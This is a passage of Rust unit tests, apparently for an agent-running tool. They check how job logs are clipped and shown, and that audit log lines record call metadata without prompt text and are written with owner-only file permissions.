        assert!(bare.starts_with("job la-r2 · state running"), "{bare}");
        assert!(bare.contains("(nothing in the log yet)"), "{bare}");
        let lines = work_logs_text(&json!({"lines": ["one", "two"]}), 40);
        assert!(lines.ends_with("one\ntwo"), "{lines}");
        // A log longer than the clip keeps its end, where the failure is.
        let long = "x".repeat(20_000);
        let t = work_logs_text(&json!({"log": long}), 40);
        assert!(t.len() < 12_000 && t.ends_with(&"x".repeat(100)), "{t}");
    }

    #[test]
    fn audit_lines_hold_no_prompt_text() {
        let dir = tempfile::tempdir().unwrap();
        let mut args = JsonObject::new();
        args.insert("prompt".into(), json!("deploy the secret sauce"));
        args.insert("agent_id".into(), json!("abc"));
        audit(
            dir.path(),
            "agent_send",
            &caller(0),
            &args,
            Ok(Some("abc-full")),
        );
        audit(dir.path(), "agent_run", &caller(1), &args, Err("depth"));
        let raw = std::fs::read_to_string(dir.path().join(AUDIT_FILE)).unwrap();
        assert!(!raw.contains("secret sauce"));
        let lines: Vec<Value> = raw
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect();
        assert_eq!(lines.len(), 2);
        assert_eq!(lines[0]["target"], "abc-full");
        assert_eq!(lines[0]["promptChars"], 23);
        assert_eq!(lines[1]["ok"], false);
        assert_eq!(lines[1]["depth"], 1);
        assert_eq!(lines[1]["target"], "abc");
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(dir.path().join(AUDIT_FILE))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }
}
